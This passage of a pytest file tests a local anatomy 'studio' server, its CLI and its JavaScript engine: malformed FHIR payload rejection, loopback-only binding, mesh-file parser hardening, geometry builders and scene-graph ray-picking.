    assert safe_basename("C:..", default="fallback.json") == "fallback.json"


def test_iter3_malformed_fhir_type_confusion_returns_400(tmp_path: Path) -> None:
    store_dir = tmp_path / "fhir_type_confusion_store"
    srv = create_studio_server(store_dir, host="127.0.0.1", port=0, quiet=True)
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        base = srv.server_url
        malformed_fhir_cases = [
            {
                "payload": {
                    "resourceType": "Observation",
                    "effectiveDateTime": "2026-04-01T00:00:00Z",
                    "code": "not-a-dict",
                    "valueQuantity": {"value": 95},
                }
            },
            {
                "payload": {
                    "resourceType": "Observation",
                    "effectiveDateTime": "2026-04-01T00:00:00Z",
                    "code": {"coding": "not-a-list"},
                    "valueQuantity": {"value": 95},
                }
            },
            {
                "payload": {
                    "resourceType": "Observation",
                    "effectiveDateTime": "2026-04-01T00:00:00Z",
                    "code": {"coding": [123]},
                    "valueQuantity": {"value": 95},
                }
            },
            {
                "payload": {
                    "resourceType": "Bundle",
                    "entry": [{"resource": "not-a-dict"}],
                }
            },
        ]

        # Fresh store: all 4 return HTTP 400 JSON with ZERO disk creation
        for body in malformed_fhir_cases:
            st, _, err = _http_json(f"{base}/api/assimilate", method="POST", body=body)
            assert st == 400, f"Expected 400 on fresh store for {body}, got {st}: {err}"
            assert err.get("error") == "invalid_assimilation_payload"
            assert not store_dir.exists(), f"Malformed FHIR 400 created store dir for {body}"

        # Populate store once, then re-test all 4 malformed FHIR payloads -> HTTP 400 & ZERO lineage mutation
        st_ok, _, _ = _http_json(
            f"{base}/api/assimilate",
            method="POST",
            body={"source_name": "valid_seed.json", "modality": "blood_lab", "metrics": {"fasting_glucose_mg_dl": 92.0}},
        )
        assert st_ok == 200
        before_sources = len(TwinStore(store_dir).list_ingested_sources())
        before_obs = len(TwinStore(store_dir).query_observations())
        for body in malformed_fhir_cases:
            st, _, err = _http_json(f"{base}/api/assimilate", method="POST", body=body)
            assert st == 400, f"Expected 400 on populated store for {body}, got {st}: {err}"
            assert len(TwinStore(store_dir).list_ingested_sources()) == before_sources
            assert len(TwinStore(store_dir).query_observations()) == before_obs
    finally:
        srv.shutdown()
        srv.server_close()
        thread.join(timeout=5)


# ---------------------------------------------------------------------------
# 4. CLI `hwm studio` Smoke Tests
# ---------------------------------------------------------------------------


def test_cli_studio_help_loopback_rejection_and_live_smoke(tmp_path: Path) -> None:
    res_help = subprocess.run(
        [sys.executable, "-m", "human_worldmodel.cli", "studio", "--help"],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res_help.returncode == 0
    for flag in ("--store", "--host", "--port", "--no-browser"):
        assert flag in res_help.stdout

    # Reject non-loopback host cleanly
    res_bad = subprocess.run(
        [sys.executable, "-m", "human_worldmodel.cli", "studio", "--host", "0.0.0.0", "--no-browser"],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res_bad.returncode == 1
    assert "non-loopback" in res_bad.stderr.lower()

    # Subprocess live server smoke test on an ephemeral free port
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        free_port = sock.getsockname()[1]

    proc = subprocess.Popen(
        [
            sys.executable,
            "-m",
            "human_worldmodel.cli",
            "studio",
            "--store",
            str(tmp_path / "cli_store"),
            "--host",
            "127.0.0.1",
            "--port",
            str(free_port),
            "--no-browser",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        healthy = False
        for _ in range(40):
            try:
                st, _, data = _http_json(f"http://127.0.0.1:{free_port}/api/health")
                if st == 200 and data.get("status") == "ok":
                    healthy = True
                    break
            except Exception:
                time.sleep(0.1)
        assert healthy, "CLI hwm studio server failed to become healthy in time"
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait(timeout=5)


# ---------------------------------------------------------------------------
# 5. Node.js Syntax Checks & Pure-JS Engine Unit Tests
# ---------------------------------------------------------------------------


@pytest.mark.skipif(shutil.which("node") is None, reason="node binary not found on PATH")
def test_js_assets_node_syntax_and_unit_suite() -> None:
    # 5a. Syntax check all 6 JS assets
    for name in STUDIO_JS_ASSETS:
        js_path = ASSETS_DIR / name
        res = subprocess.run(["node", "--check", str(js_path)], capture_output=True, text=True, check=False)
        assert res.returncode == 0, f"node --check failed for {name}: {res.stderr}"

    # 5b. Run thorough Node.js unit test script exercising Math, MeshLoaders, AnatomyGeom, Scenes5Scale
    node_script = r"""
const assert = require('assert');
const path = require('path');

const dir = process.argv[1];
const MathLib = require(path.join(dir, 'hwm_math.js'));
const PBR = require(path.join(dir, 'hwm_gl_pbr.js'));
const Loaders = require(path.join(dir, 'hwm_mesh_loaders.js'));
const Geom = require(path.join(dir, 'hwm_anatomy_geom.js'));
const Scenes = require(path.join(dir, 'hwm_scenes_5scale.js'));

// --- 1. hwm_math.js ---
const mA = MathLib.Mat4.composeTRS([1, 2, 3], [0.2, 0.5, -0.3], [2.0, 0.5, 1.5]);
const mInv = MathLib.Mat4.invert(mA);
assert(mInv !== null, 'Mat4.invert must succeed');
const mId = MathLib.Mat4.multiply(mA, mInv);
for (let r = 0; r < 4; r++) {
  for (let c = 0; c < 4; c++) {
    const expected = r === c ? 1.0 : 0.0;
    assert(Math.abs(mId[c * 4 + r] - expected) < 1e-4, `Identity mismatch at (${r},${c})`);
  }
}
// Aliasing safety: Mat4.multiply(a, b, a)
const mCopy = MathLib.Mat4.clone(mA);
MathLib.Mat4.multiply(mCopy, mInv, mCopy);
assert(Math.abs(mCopy[0] - 1.0) < 1e-4 && Math.abs(mCopy[12]) < 1e-4, 'Mat4.multiply aliasing failed');

// normalMatrix3 on non-uniform scale [2, 0.5, 1]
const mScale = MathLib.Mat4.fromScaling([2.0, 0.5, 1.0]);
const nMat = MathLib.Mat4.normalMatrix3(mScale);
assert(Math.abs(nMat[0] - 0.5) < 1e-5 && Math.abs(nMat[4] - 2.0) < 1e-5, 'normalMatrix3 failed');

// Quat.slerp antipodal shortest arc
const q1 = MathLib.Quat.fromAxisAngle([0, 1, 0], 0.1);
const q2 = new Float32Array([-q1[0], -q1[1], -q1[2], -q1[3]]);
const qMid = MathLib.Quat.slerp(q1, q2, 0.5);
assert(Number.isFinite(qMid[3]) && Math.abs(Math.hypot(qMid[0], qMid[1], qMid[2], qMid[3]) - 1.0) < 1e-4);

// Ray intersections
const ray = { origin: [0, 0, 5], direction: [0, 0, -1] };
assert(Math.abs(MathLib.Ray.raySphereIntersect(ray, [0, 0, 0], 1.0) - 4.0) < 1e-5);
assert(MathLib.Ray.raySphereIntersect(ray, [5, 0, 0], 1.0) === null);
assert(Math.abs(MathLib.Ray.rayAABBIntersect(ray, [-1, -1, -1], [1, 1, 1]) - 4.0) < 1e-5);
assert(MathLib.Ray.rayAABBIntersect(ray, [3, 3, -1], [4, 4, 1]) === null);

// --- 2. hwm_mesh_loaders.js (Synthetic Cube in Binary STL, "solid " Binary STL, ASCII STL, OBJ, GLB, Draco) ---
const cubeVerts = [
  [-1,-1, 1], [ 1,-1, 1], [ 1, 1, 1], [-1, 1, 1],
  [-1,-1,-1], [ 1,-1,-1], [ 1, 1,-1], [-1, 1,-1],
];
const cubeTris = [
  [0,1,2],[0,2,3], [5,4,7],[5,7,6],
  [4,0,3],[4,3,7], [1,5,6],[1,6,2],
  [3,2,6],[3,6,7], [4,5,1],[4,1,0],
];

function makeBinarySTL(headerText) {
  const buf = new ArrayBuffer(84 + cubeTris.length * 50);
  const u8 = new Uint8Array(buf);
  for (let i = 0; i < headerText.length && i < 80; i++) u8[i] = headerText.charCodeAt(i);
  const view = new DataView(buf);
  view.setUint32(80, cubeTris.length, true);
  for (let i = 0; i < cubeTris.length; i++) {
    const base = 84 + i * 50;
    const tri = cubeTris[i];
    for (let v = 0; v < 3; v++) {
      const p = cubeVerts[tri[v]];
      view.setFloat32(base + 12 + v * 12, p[0], true);
      view.setFloat32(base + 16 + v * 12, p[1], true);
      view.setFloat32(base + 20 + v * 12, p[2], true);
    }
  }
  return buf;
}

const binRes = Loaders.parseSTL(makeBinarySTL('binary_cube_mesh'));
assert.strictEqual(binRes.format, 'stl-binary');
assert.strictEqual(binRes.triangleCount, 12);

// Critical "solid " binary STL trap guard
const solidBinRes = Loaders.parseSTL(makeBinarySTL('solid exported_from_slicer_binary'));
assert.strictEqual(solidBinRes.format, 'stl-binary');
assert.strictEqual(solidBinRes.triangleCount, 12);

// ASCII STL
let asciiLines = ['solid cube'];
for (const [a, b, c] of cubeTris) {
  asciiLines.push('facet normal 0 0 1', 'outer loop');
  for (const idx of [a, b, c]) asciiLines.push(`vertex ${cubeVerts[idx].join(' ')}`);
  asciiLines.push('endloop', 'endfacet');
}
asciiLines.push('endsolid cube');
const asciiRes = Loaders.parseSTL(Buffer.from(asciiLines.join('\n'), 'utf8'));
assert.strictEqual(asciiRes.format, 'stl-ascii');
assert.strictEqual(asciiRes.triangleCount, 12);

// OBJ with quads & negative indices & missing normals
const objText = [
  '# synthetic unit cube with quads',
  'v -1 -1  1', 'v  1 -1  1', 'v  1  1  1', 'v -1  1  1',
  'v -1 -1 -1', 'v  1 -1 -1', 'v  1  1 -1', 'v -1  1 -1',
  'vt 0 0', 'vt 1 0', 'vt 1 1', 'vt 0 1',
  'f 1/1 2/2 3/3 4/4',
  'f 6/1 5/2 8/3 7/4',
  'f -4 -8 -5 -1',
  'f 2 6 7 3',
  'f 4 3 7 8',
  'f 5 6 2 1',
].join('\n');
const objRes = Loaders.parseOBJ(objText);
assert.strictEqual(objRes.format, 'obj');
assert.strictEqual(objRes.triangleCount, 12);
assert.strictEqual(objRes.normals.length, objRes.vertexCount * 3);

// Uncompressed GLB with interleaved positions (byteStride=16) + UNSIGNED_SHORT indices + node translation
function makeGLB(jsonObj, binU8) {
  const jsonStr = JSON.stringify(jsonObj);
  const jsonBytesRaw = Buffer.from(jsonStr, 'utf8');
  const jsonPad = (4 - (jsonBytesRaw.length % 4)) % 4;
  const jsonLen = jsonBytesRaw.length + jsonPad;
  const binPad = (4 - (binU8.length % 4)) % 4;
  const binLen = binU8.length + binPad;
  const total = 12 + 8 + jsonLen + (binU8.length > 0 ? 8 + binLen : 0);
  const out = new ArrayBuffer(total);
  const u8 = new Uint8Array(out);
  const view = new DataView(out);
  view.setUint32(0, 0x46546C67, true);
  view.setUint32(4, 2, true);
  view.setUint32(8, total, true);
  view.setUint32(12, jsonLen, true);
  view.setUint32(16, 0x4E4F534A, true);
  u8.set(jsonBytesRaw, 20);
  for (let i = 0; i < jsonPad; i++) u8[20 + jsonBytesRaw.length + i] = 0x20;
  if (binU8.length > 0) {
    const binOff = 20 + jsonLen;
    view.setUint32(binOff, binLen, true);
    view.setUint32(binOff + 4, 0x004E4942, true);
    u8.set(binU8, binOff + 8);
  }
  return out;
}

const posBufLen = cubeVerts.length * 16; // byteStride = 16
const idxBufLen = cubeTris.length * 3 * 2; // UNSIGNED_SHORT
const binArr = new ArrayBuffer(posBufLen + idxBufLen);
const binView = new DataView(binArr);
for (let i = 0; i < cubeVerts.length; i++) {
  binView.setFloat32(i * 16, cubeVerts[i][0], true);
  binView.setFloat32(i * 16 + 4, cubeVerts[i][1], true);
  binView.setFloat32(i * 16 + 8, cubeVerts[i][2], true);
}
for (let i = 0; i < cubeTris.length; i++) {
  for (let k = 0; k < 3; k++) {
    binView.setUint16(posBufLen + (i * 3 + k) * 2, cubeTris[i][k], true);
  }
}
const gltfJson = {
  asset: { version: '2.0' },
  scene: 0,
  scenes: [{ nodes: [0] }],
  nodes: [{ mesh: 0, translation: [0.5, 1.0, 0.0] }],
  meshes: [{ primitives: [{ attributes: { POSITION: 0 }, indices: 1 }] }],
  buffers: [{ byteLength: posBufLen + idxBufLen }],
  bufferViews: [
    { buffer: 0, byteOffset: 0, byteLength: posBufLen, byteStride: 16 },
    { buffer: 0, byteOffset: posBufLen, byteLength: idxBufLen },
  ],
  accessors: [
    { bufferView: 0, componentType: 5126, count: cubeVerts.length, type: 'VEC3' },
    { bufferView: 1, componentType: 5123, count: cubeTris.length * 3, type: 'SCALAR' },
  ],
};
const glbRes = Loaders.loadMeshFile('organ_heart.glb', makeGLB(gltfJson, new Uint8Array(binArr)), 'organ_heart');
assert.strictEqual(glbRes.format, 'glb');
assert.strictEqual(glbRes.triangleCount, 12);
assert.strictEqual(glbRes.slotId, 'organ_heart');
assert(Math.abs(glbRes.bounds.center[1] - 1.30) < 0.02);

// Friendly error on Draco-compressed GLB
const dracoGlb = makeGLB({ asset: { version: '2.0' }, extensionsRequired: ['KHR_draco_mesh_compression'] }, new Uint8Array(0));
assert.throws(() => Loaders.parseGLB(dracoGlb), /KHR_draco_mesh_compression/);
assert.throws(() => Loaders.parseSTL(new ArrayBuffer(10)), /empty or truncated/i);
assert.throws(() => Loaders.parseOBJ(''), /empty/i);
assert.throws(() => Loaders.parseGLB(new ArrayBuffer(32)), /magic/i);

// --- 3. hwm_anatomy_geom.js (Exercise all 22+ builders) ---
const allGeoms = [
  Geom.createLathe([[0.05, 0], [0.1, 0.1], [0.02, 0.2]], 16),
  Geom.createLoftedSpline([{ y: 0, rx: 0.1, rz: 0.1 }, { y: 0.2, rx: 0.14, rz: 0.12 }, { y: 0.4, rx: 0.08, rz: 0.08 }], 16),
  Geom.createTubeAlongBezier([[0,0,0],[0.1,0.1,0],[0.2,0.1,0.1],[0.3,0,0.2]], 0.01, 16, 8),
  Geom.createDeformedSphere(0.1, 12, 16),
  Geom.createCapsule([0,0,0], [0,0.3,0], 0.02, 0.015),
  Geom.createMuscleBelly([0,0,0], [0,0.25,0], 0.03),
  Geom.createArrowVector(0.2),
  Geom.createCutawayShell(0.3),
  Geom.createVertebra(1.0, 'lumbar'),
  Geom.createRibPair(3, 1.3, 0.14, 0.09, 0.04),
  Geom.createDiscFEMMesh(),
  Geom.createCartilagePlateauFEMMesh(),
  Geom.createHeartFourChamber(),
  Geom.createBiLobedLiver(),
  Geom.createLungLobe('left'),
  Geom.createKidneyBean('right'),
  Geom.createCorticalHemisphere('left'),
  Geom.createMitochondrion(),
  Geom.createPhospholipidBilayer(),
  Geom.createDoubleHelix(),
  Geom.createStudioFloorGrid(),
  Geom.createPelvisHalf('left'),
  Geom.createCranium(),
  Geom.createMandible(),
  Geom.createDermalBody(),
];
for (let gi = 0; gi < allGeoms.length; gi++) {
  const g = allGeoms[gi];
  assert(g.vertexCount > 0 && g.triangleCount > 0, `Geom ${gi} empty`);
  assert.strictEqual(g.positions.length, g.vertexCount * 3);
  assert.strictEqual(g.normals.length, g.vertexCount * 3);
  assert.strictEqual(g.uvs.length, g.vertexCount * 2);
  assert.strictEqual(g.stress.length, g.vertexCount);
  assert.strictEqual(g.indices.length, g.triangleCount * 3);
  for (let i = 0; i < g.indices.length; i++) assert(g.indices[i] < g.vertexCount);
  for (let i = 0; i < g.vertexCount; i++) {
    const nLen = Math.hypot(g.normals[i*3], g.normals[i*3+1], g.normals[i*3+2]);
    assert(Number.isFinite(nLen) && nLen > 0.98 && nLen < 1.02, `Bad normal length in geom ${gi}: ${nLen}`);
  }
}
// Verify non-trivial spatial stress variation on FEM meshes
const disc = Geom.createDiscFEMMesh();
const discMin = Math.min(...disc.stress), discMax = Math.max(...disc.stress);
assert(discMax - discMin > 0.35, `Disc FEM stress range too narrow: ${discMin}..${discMax}`);
const knee = Geom.createCartilagePlateauFEMMesh();
const kneeMin = Math.min(...knee.stress), kneeMax = Math.max(...knee.stress);
assert(kneeMax - kneeMin > 0.45, `Knee FEM stress range too narrow: ${kneeMin}..${kneeMax}`);

// --- 4. hwm_scenes_5scale.js ---
const mockRenderer = {
  uploadMesh: (g) => ({ vao: { id: 1 }, bounds: g.bounds, vertexCount: g.vertexCount, triangleCount: g.triangleCount }),
  disposeMesh: () => {},
  createParticleSystem: (n) => ({ maxCount: n, activeCount: 0, posData: new Float32Array(n*3), colorData: new Float32Array(n*4), paramData: new Float32Array(n*4), modelMatrix: MathLib.Mat4.identity(), scaleFade: 1, upload: () => {} }),
};
const scene = new Scenes.SceneGraph5Scale(mockRenderer);
const stats = scene.getStats();
assert(stats.nodeCount >= 30, `Expected >=30 nodes, got ${stats.nodeCount}`);
assert.strictEqual(stats.slotCount, 15, `Expected 15 drop-in slots, got ${stats.slotCount}`);

// Verify all 6 L5 signaling nodes exist and default honestly to Abstract / Surrogate
for (const pwId of ['insulin_receptor', 'glut4', 'ampk', 'mtor', 'nfkb', 'nrf2']) {
  const n = scene.nodeById.get('pathway_' + pwId);
  assert(n, `Missing L5 node pathway_${pwId}`);
  assert.strictEqual(n.calibration_status, 'Abstract / Surrogate');
  assert(n.upgrade_hint && n.upgrade_hint.length > 10);
}

// Verify replaceSlotMesh elevates to L2 Subject MRI 3D Mesh and revertSlotMesh restores
const replaced = scene.replaceSlotMesh('fem_l4_l5_disc', binRes, 'subject_l4_l5.stl');
assert.strictEqual(replaced.fidelity_tier, 'L2');
assert.strictEqual(replaced.calibration_status, 'Subject-Calibrated');
assert.strictEqual(replaced.badge_override, 'L2 Subject MRI 3D Mesh');
scene.revertSlotMesh('fem_l4_l5_disc', { body_systems: [], plugins: [], scale_views: {} });
assert.strictEqual(replaced.badge_override, null);

// --- 5. Iteration 2 Regression Assertions ---
// 5a. GLSL ES 3.00 VS_PBR_SOURCE uses aUV.y (never uninitialized vUV.y before vUV = aUV)
const vsMain = PBR.VS_PBR_SOURCE.slice(PBR.VS_PBR_SOURCE.indexOf('void main()'));
const firstVuvAssign = vsMain.indexOf('vUV =');
const firstVuvRead = vsMain.indexOf('vUV.');
assert(firstVuvRead === -1 || firstVuvRead > firstVuvAssign, 'VS_PBR_SOURCE must not read vUV before assigning vUV = aUV');
assert(vsMain.includes('clamp(aUV.y, 0.0, 1.0)'), 'VS_PBR_SOURCE Mode 2 must use aUV.y');

// 5b. fem_knee_cartilage & organ_lungs centered locally + L4-L5 disc aligned at y=1.0125
const kneeFemNode = scene.nodeById.get('fem_knee_cartilage');
assert(kneeFemNode && Array.isArray(kneeFemNode.localPosition), 'fem_knee_cartilage must have localPosition');
assert(Math.abs(kneeFemNode.geometry.bounds.center[1]) < 0.02, `fem_knee_cartilage local center.y should be ~0, got ${kneeFemNode.geometry.bounds.center[1]}`);
assert(Math.abs(kneeFemNode.localPosition[1] - 0.478) < 1e-4);

const lungsNode = scene.nodeById.get('organ_lungs');
assert(lungsNode && Array.isArray(lungsNode.localPosition), 'organ_lungs must have localPosition');
assert(Math.abs(lungsNode.geometry.bounds.center[1]) < 0.02, `organ_lungs local center.y should be ~0, got ${lungsNode.geometry.bounds.center[1]}`);

const l4Node = scene.nodeById.get('fem_l4_l5_disc');
assert(Math.abs(l4Node.localPosition[1] - 1.0125) < 1e-4, `fem_l4_l5_disc should sit at L4-L5 gap y=1.0125, got ${l4Node.localPosition[1]}`);

// 5c. Ray.rayAABBIntersect & raySphereIntersect zero-direction return null (never Infinity/NaN)
assert.strictEqual(MathLib.Ray.rayAABBIntersect({ origin: [0, 0, 0], direction: [0, 0, 0] }, [-1, -1, -1], [1, 1, 1]), null);
assert.strictEqual(MathLib.Ray.raySphereIntersect({ origin: [0, 0, 0], direction: [0, 0, 0] }, [0, 0, 0], 1.0), null);

// 5d. Hardened GLB parser rejects negative offset/count, byteStride < elemSize, short NORMAL/UV, and cyclic nodes cleanly (Error, NOT RangeError)
const triBin = new Uint8Array(new Float32Array([0,0,0, 1,0,0, 0,1,0]).buffer);
const negOffsetGlb = makeGLB({
  asset: { version: '2.0' },
  meshes: [{ primitives: [{ attributes: { POSITION: 0 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: -12, byteLength: 36 }],
  accessors: [{ bufferView: 0, componentType: 5126, count: 3, type: 'VEC3' }],
}, triBin);
assert.throws(() => Loaders.parseGLB(negOffsetGlb), (err) => !(err instanceof RangeError) && /byteOffset/i.test(err.message));

const negCountGlb = makeGLB({
  asset: { version: '2.0' },
  meshes: [{ primitives: [{ attributes: { POSITION: 0 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 36 }],
  accessors: [{ bufferView: 0, componentType: 5126, count: -3, type: 'VEC3' }],
}, triBin);
assert.throws(() => Loaders.parseGLB(negCountGlb), (err) => !(err instanceof RangeError) && /count/i.test(err.message));

const shortNormGlb = makeGLB({
  asset: { version: '2.0' },
  meshes: [{ primitives: [{ attributes: { POSITION: 0, NORMAL: 1 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 36 }],
  accessors: [
    { bufferView: 0, componentType: 5126, count: 3, type: 'VEC3' },
    { bufferView: 0, componentType: 5126, count: 1, type: 'VEC3' },
  ],
}, triBin);
assert.throws(() => Loaders.parseGLB(shortNormGlb), (err) => !(err instanceof RangeError) && /NORMAL/i.test(err.message));

const shortUvGlb = makeGLB({
  asset: { version: '2.0' },
  meshes: [{ primitives: [{ attributes: { POSITION: 0, TEXCOORD_0: 1 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 36 }],
  accessors: [
    { bufferView: 0, componentType: 5126, count: 3, type: 'VEC3' },
    { bufferView: 0, componentType: 5126, count: 1, type: 'VEC2' },
  ],
}, triBin);
assert.throws(() => Loaders.parseGLB(shortUvGlb), (err) => !(err instanceof RangeError) && /TEXCOORD_0/i.test(err.message));

const cyclicGlb = makeGLB({
  asset: { version: '2.0' },
  scene: 0,
  scenes: [{ nodes: [0] }],
  nodes: [{ mesh: 0, children: [1] }, { children: [0] }],
  meshes: [{ primitives: [{ attributes: { POSITION: 0 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 36 }],
  accessors: [{ bufferView: 0, componentType: 5126, count: 3, type: 'VEC3' }],
}, triBin);
assert.throws(() => Loaders.parseGLB(cyclicGlb), (err) => !(err instanceof RangeError) && /Cyclic/i.test(err.message));

// 5d-iter3. Schema-invalid glTF node.matrix / TRS non-numeric values throw clean Error (never NaN)
const badMatrixGlb = makeGLB({
  asset: { version: '2.0' },
  scene: 0,
  scenes: [{ nodes: [0] }],
  nodes: [{ mesh: 0, matrix: ['bad', 0, 0, 0, 0, 1, 0, 0, 0, 0, 1, 0, 0, 0, 0, 1] }],
  meshes: [{ primitives: [{ attributes: { POSITION: 0 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 36 }],
  accessors: [{ bufferView: 0, componentType: 5126, count: 3, type: 'VEC3' }],
}, triBin);
assert.throws(() => Loaders.parseGLB(badMatrixGlb), (err) => !(err instanceof RangeError) && /non-finite glTF node transform/i.test(err.message));

const badTrsGlb = makeGLB({
  asset: { version: '2.0' },
  scene: 0,
  scenes: [{ nodes: [0] }],
  nodes: [{ mesh: 0, translation: [0, 'bad', 0] }],
  meshes: [{ primitives: [{ attributes: { POSITION: 0 } }] }],
  buffers: [{ byteLength: triBin.byteLength }],
  bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 36 }],
  accessors: [{ bufferView: 0, componentType: 5126, count: 3, type: 'VEC3' }],
}, triBin);
assert.throws(() => Loaders.parseGLB(badTrsGlb), (err) => !(err instanceof RangeError) && /non-finite glTF node transform/i.test(err.message));

// 5e. Tiered interior-first ray-picking in L2, L3, and L5 (all 6 pathway nodes!)
const rect = { left: 0, top: 0, width: 1280, height: 800 };
const cam = new MathLib.OrbitCamera(Scenes.CAMERA_PRESETS.L2);
scene.setScale(2, null, true);
scene.update(0.016, 1.0, {});
for (const [cx, cy] of [[640, 320], [690, 520], [640, 420], [640, 150]]) {
  const r2 = cam.pickRay(cx, cy, rect);
  const h2 = scene.pickNode(r2.origin, r2.direction);
  assert(h2 && h2.node.component_id !== 'dermal_shell', `L2 pick at (${cx},${cy}) should not hit dermal_shell, got ${h2 && h2.node.component_id}`);
}

cam.flyTo(Scenes.CAMERA_PRESETS.L3_heart, 0);
scene.setScale(3, 'heart', true);
scene.update(0.016, 1.0, {});
const rHeart = cam.pickRay(640, 400, rect);
const hHeart = scene.pickNode(rHeart.origin, rHeart.direction);
assert.strictEqual(hHeart && hHeart.node.component_id, 'organ_heart', `L3_heart pick should hit organ_heart, got ${hHeart && hHeart.node.component_id}`);

cam.flyTo(Scenes.CAMERA_PRESETS.L5, 0);
scene.setScale(5, null, true);
scene.update(0.016, 1.75, {}); // non-zero time so pathway nodes are rotated!
const vp5 = cam.getViewProjMatrix(rect.width / rect.height);
for (const ps of Scenes.L5_PATHWAY_SPECS) {
  const p = ps.pos;
  const cx5 = vp5[0]*p[0] + vp5[4]*p[1] + vp5[8]*p[2] + vp5[12];
  const cy5 = vp5[1]*p[0] + vp5[5]*p[1] + vp5[9]*p[2] + vp5[13];
  const cw5 = vp5[3]*p[0] + vp5[7]*p[1] + vp5[11]*p[2] + vp5[15];
  const sx = (cx5 / cw5 * 0.5 + 0.5) * rect.width;
  const sy = (0.5 - cy5 / cw5 * 0.5) * rect.height;
  const r5 = cam.pickRay(sx, sy, rect);
  const h5 = scene.pickNode(r5.origin, r5.direction);
  assert.strictEqual(h5 && h5.node.component_id, ps.componentId, `L5 pick should hit ${ps.componentId}, got ${h5 && h5.node.component_id}`);
}

// 5f. rebuildGPUResources recreates procedural + custom meshes and particle systems; invisible particles skipped
let uploadCount = 0;
let particleUploadCounts = { blood: 0, neural: 0, cellAtpGlut4: 0, cellRosSignals: 0 };
const trackedRenderer = {
  uploadMesh: (g) => { uploadCount += 1; return { vao: { id: uploadCount }, bounds: g.bounds, vertexCount: g.vertexCount, triangleCount: g.triangleCount }; },
  disposeMesh: () => {},
  createParticleSystem: (n) => {
    const key = n === 420 ? 'blood' : (n === 360 ? 'neural' : (n === 340 ? 'cellAtpGlut4' : 'cellRosSignals'));
    return {
      maxCount: n, activeCount: 0, posData: new Float32Array(n*3), colorData: new Float32Array(n*4), paramData: new Float32Array(n*4),
      modelMatrix: MathLib.Mat4.identity(), scaleFade: 1,
      upload: () => { particleUploadCounts[key] += 1; },
    };
  },
};
// Opening a body or a reference surface needs fades, not a second set of meshes.
const lazyScene = new Scenes.SceneGraph5Scale(trackedRenderer, { lazyGeometry: true });
const skinOpacity = lazyScene.layerOpacities.skin;
lazyScene.targetLayerOpacities.skin = skinOpacity > 0.5 ? 0 : 1;
const layersOnly = lazyScene.update(0.016, 0.5, {}, { layersOnly: true });
assert.notStrictEqual(lazyScene.layerOpacities.skin, skinOpacity);
assert.deepStrictEqual(layersOnly, { drawItems: [], particleSystems: [] });
lazyScene.rebuildGPUResources();
assert.strictEqual(uploadCount, 0);
assert.deepStrictEqual(lazyScene.particleSystems, {});
lazyScene.setScale(5, null, true);
const firstCell = lazyScene.update(0.016, 0.6, {});
assert(firstCell.drawItems.length && uploadCount > 0);
assert.strictEqual(firstCell.particleSystems.length, 4);
const firstBlood = lazyScene.particleSystems.blood;
lazyScene.update(0.016, 0.7, {});
assert.strictEqual(lazyScene.particleSystems.blood, firstBlood);
lazyScene.rebuildGPUResources();
assert.notStrictEqual(lazyScene.particleSystems.blood, firstBlood);

const scene2 = new Scenes.SceneGraph5Scale(trackedRenderer);
scene2.replaceSlotMesh('organ_heart', binRes, 'custom_heart.stl');
const beforeRebuild = uploadCount;
scene2.rebuildGPUResources();
assert(uploadCount >= beforeRebuild + scene2.nodes.length + 1, 'rebuildGPUResources must re-upload all nodes + custom mesh');
assert.strictEqual(scene2.nodeById.get('organ_heart').custom_mesh_name, 'custom_heart.stl');

// In L5, macro blood & neural particles must have activeCount=0 and 0 upload() calls
scene2.setScale(5, null, true);
particleUploadCounts = { blood: 0, neural: 0, cellAtpGlut4: 0, cellRosSignals: 0 };
scene2.update(0.016, 1.0, {});
assert.strictEqual(particleUploadCounts.blood, 0);
assert.strictEqual(particleUploadCounts.neural, 0);
assert.strictEqual(scene2.particleSystems.blood.activeCount, 0);
assert.strictEqual(scene2.particleSystems.neural.activeCount, 0);
assert(particleUploadCounts.cellAtpGlut4 === 1 && particleUploadCounts.cellRosSignals === 1);

console.log('NODE_JS_UNIT_TESTS_PASSED', JSON.stringify(stats));
"""
    res = subprocess.run(
        ["node", "-e", node_script, str(ASSETS_DIR)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res.returncode == 0, f"Node.js JS unit tests failed:\nSTDOUT:\n{res.stdout}\nSTDERR:\n{res.stderr}"
    assert "NODE_JS_UNIT_TESTS_PASSED" in res.stdout
